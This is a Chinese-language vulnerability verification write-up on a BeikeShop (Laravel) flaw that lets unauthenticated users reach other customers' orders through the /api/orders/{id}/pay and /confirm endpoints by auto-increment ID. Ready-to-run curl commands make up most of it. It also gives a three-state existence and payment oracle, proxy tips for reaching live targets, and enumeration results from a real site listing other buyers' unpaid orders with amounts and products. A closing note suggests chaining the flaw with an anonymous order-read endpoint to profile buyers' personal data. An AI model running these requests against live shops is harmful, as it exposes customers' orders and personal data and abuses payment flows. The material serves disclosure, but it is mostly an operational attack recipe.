# BeikeShop（Laravel）ShopAPI 订单支付/确认接口：按自增主键绑定 + 无鉴权 + 无归属校验

## 0. 一句话

`POST /api/orders/{id}/pay` 与 `POST /api/orders/{id}/confirm` 以自增主键做 Laravel 路由绑定，路由没有 auth 中间件；`PaymentService::__construct()` 在 `current_customer()` 为空时把订单归属过滤整条让渡给 `OrderRepo::getOrderByIdOrNumber($id, null)`，而该仓储在 `customerId=0` 时**不追加** `where('customer_id', ...)`。结果是：匿名者仅凭自增主键即可命中任意他人订单，并可把他人**未支付**订单推进到渠道支付的参数生成阶段（回显 `Empty payment params for <channel>` / `Invalid stripe secret key`）。

## 1. 前置

- 目标为 BeikeShop / Laravel 系商城（ORM 异常为 `Beike\Models\Order`），`/api/orders/{id}/pay`、`/api/orders/{id}/confirm` 可达。
- 零 Cookie / 零 Authorization / 零 CSRF / 零前端会话。
- 请求头**必须**带 `Accept: application/json`，否则回落 HTML 分支（web 面挂 `checkout_auth` → 302 登录页），看不到判据。
- 出网：部分实例直连 Cloudflare 边缘恒 403/548，需经一个可用出口代理（本环境实测 `http://127.0.0.1:17890`）；能直连的目标用 `curl --noproxy '*'`，串行 ≥1.5s。
- 准备一个已存在订单 id 作正控。

## 2. 三态判据（存在性 / 支付态 oracle）

```bash
H=https://<TARGET>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 存在且未支付
curl -s -A "$UA" -H 'Accept: application/json' -H 'Content-Type: application/json' \
  -X POST -d '{}' "$H/api/orders/500/pay" -w '\n[%{http_code} %{size_download}B]\n'
# 期望：422 Empty customer / Empty payment params for <channel>（已查到订单并进入业务逻辑）

# ② 存在且已支付
curl -s -A "$UA" -H 'Accept: application/json' -H 'Content-Type: application/json' \
  -X POST -d '{}' "$H/api/orders/1000/pay" -w '\n[%{http_code} %{size_download}B]\n'
# 期望：200/422 且含 "The order already has been paid"，并可能回 payment_method_code
#       本例见过 payermax / x_wallet_pay / payssion

# ③ 不存在
curl -s -A "$UA" -H 'Accept: application/json' -H 'Content-Type: application/json' \
  -X POST -d '{}' "$H/api/orders/999999999/pay"
# 期望：500 {"code":500,"message":"No query results for model [Beike\\Models\\Order] 999999999"}
```

`/confirm` 同形：存在的 id → 422 `Empty customer`（已查到订单并进入确认逻辑，卡在缺 customer 上下文）；不存在的 id → 500 `No query results for model [Beike\Models\Order] {id}`。

判据：三种响应稳定可区分，且全程没有任何 401/403 鉴权挑战。

## 3. 入参是自增主键，不是对外订单号（关键负控）

用真实 13 位对外订单号打同一接口：

```bash
curl -s -A "$UA" -H 'Accept: application/json' -H 'Content-Type: application/json' \
  -X POST -d '{}' "$H/api/orders/2026011154756/pay"
# 恒 500 No query results for model [Beike\Models\Order] 2026011154756
```

说明路由参数直接做 `Order::findOrFail($id)` 绑定自增主键。这一步是排除「接口按订单号查单属正常设计」的替代解释。

## 4. 深度实证：匿名请求确实穿过构造函数与 unpaid 状态门，进入渠道支付服务

### 4.1 源码链路

1. `PaymentService::__construct()`：`is_numeric($_order)` → `OrderRepo::getOrderByIdOrNumber($id, current_customer())`；`OrderRepo.php` 在 `customerId = 0`（匿名）时不追加 `where('customer_id', ...)`，直接命中 id 对应订单。
2. 构造函数状态门：`$this->order->status != 'unpaid'` 时抛 `The order already has been paid`。
3. `pay()/mobilePay()`：未注册 `service.payment.mobile_pay.data` hook 时抛 `Empty payment params for {$orderPaymentCode}, please add filter hook: service.payment.pay.data`（`beike/Shop/Services/PaymentService.php:85-87`）；Stripe 渠道则进入 `StripeService` 做密钥校验。

### 4.2 线上回显（零凭据，每条单发）

```bash
J=(-H 'Accept: application/json' -H 'Content-Type: application/json')
curl -s -A "$UA" "${J[@]}" -X POST -d '{}' "$H/api/orders/4800/pay"
# 422 {"status":"fail","message":"Empty payment params for payssion, please add filter hook: service.payment.pay.data","data":[]}
curl -s -A "$UA" "${J[@]}" -X POST -d '{}' "$H/api/orders/4700/pay"
# 422 Empty payment params for x_wallet_pay
curl -s -A "$UA" "${J[@]}" -X POST -d '{}' "$H/api/orders/4705/pay"
# 422 {"status":"fail","message":"Invalid stripe secret key","data":[]}
```

这两类文案在源码中分别只出自 `PaymentService::mobilePay()` 的 `throw` 与 `StripeService` 的密钥校验，**因此回显本身就是「已穿过构造函数与 unpaid 门、到达渠道支付服务」的直接证据**，不需要读源码也能判定。

`Invalid stripe secret key` 还说明：请求已进入 `StripeService`（即该渠道的 `mobile_pay` hook 已注册），只是站点密钥无效拿不到 `client_secret`。

### 4.3 规模标定（脚样本体即可复跑）

id 区间遍历（本例 4300..4959，660 个 id，8 线程）：

```
probed 660 → unpaid 382
payment_method_code 分布: payermax 254 / payssion 91 / x_wallet_pay 35 / crypto 2
代表样本：4800(=2026111094874, payssion, 0.77, Google Play US 5$)、4700(19.80, x_wallet_pay, ChatGPT Plus)、
          4500(9.70, PUBG UC)、4705(crypto, 5.26, Steam MY 20)、4752(crypto, 11.05)
```

判读：382 条**他人**未支付订单可被匿名者逐条投入支付流程。

### 4.4 面间对照（证明缺口在 ShopAPI 面）

```bash
curl -s -A "$UA" -o /dev/null -w '%{http_code}\n' "$H/orders/2026111094874/pay"
# 302，Location: https://<TARGET>/login
```

web 面同名动作挂 `checkout_auth` 需登录，只有 ShopAPI 面缺 —— 缺口定位精确到 `/api/orders/{id}/pay`。

## 5. 影响上限（已证的断点，别夸大）

| 断点 | 现象 |
|---|---|
| 拿不到可用支付参数 | payssion / payermax / x_wallet_pay 三渠道线上未注册 `service.payment.mobile_pay.data` hook，恒 `Empty payment params`；crypto/stripe 单命中 Stripe hook 但回 `Invalid stripe secret key`，产不出 client_secret |
| 状态不可推进 | `POST /api/orders/{id}/confirm` 恒 422 `Empty customer`（需登录 customer 上下文） |
| 回调面封死 | `/callback/{stripe,wtp,paypal,payermax,crypto}`、`/payermax/notify`、`/wtp/{id}`、`/stripe/capture`、`/stripe/payment-intent` 全部 405；`GET /callback/*` nginx 404/548B；仅 `/payssion/init` 存在且回 500 `CSRF token mismatch.` |
| 无状态翻转 | 全部被扫订单在操作后仍为 `unpaid`，未观察到任何 paid/shipped/completed 变化 |

结论：本条坐实的是**支付发起入口的访问控制缺失 + 订单空间可低成本标定**；能否升级成零元/低价获卡，取决于该实例是否注册了渠道 `mobile_pay` hook 且密钥有效，不可默认成立。

## 6. 无副作用对照

调用前后记录订单状态（本例 4700 / 4500 / 500 三笔）：状态均未变化。`/pay` 对已支付单只回文案；`/confirm` 因缺 customer 上下文停在 422，未发生支付态变更。

## 7. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 只打一个 id 就下结论 | 必须三态（存在已付 / 存在未付 / 不存在）+ 订单号负控 |
| 用 13 位订单号打 | 恒 500，误判「接口不通」；入参必须是自增 id |
| 走代理后看不到 Laravel 原文 | 代理/CF 改写了 500 页；改用 `curl --noproxy '*'` 或换出口重放 |
| 返回 302 / HTML 登录页 | 漏了 `Accept: application/json`，回落 web 面 `checkout_auth` |
| 把 422 `Empty customer` / `Empty payment params` 当失败 | 它们正是「订单存在且已进入业务逻辑」的正证据 |
| 换了 BeikeShop 版本文案不同 | 判据是「三态可分 + 无鉴权挑战 + 进入渠道服务」，不是固定字符串 |

## 8. 边界

- 未注册 `mobile_pay` hook 或密钥无效时拿不到可支付参数，此时**不构成**已实现的获卡通道。
- 批量枚举请控制速率并只做点值/小区间标定，报告里不宜放大为「可遍历全站订单」。
- 与同产品的 `GET /api/orders/{id}` 匿名读单（买家 PII / 商品 / 金额）组合可形成完整画像 + 支付双通道，两者共用同一匿名入口。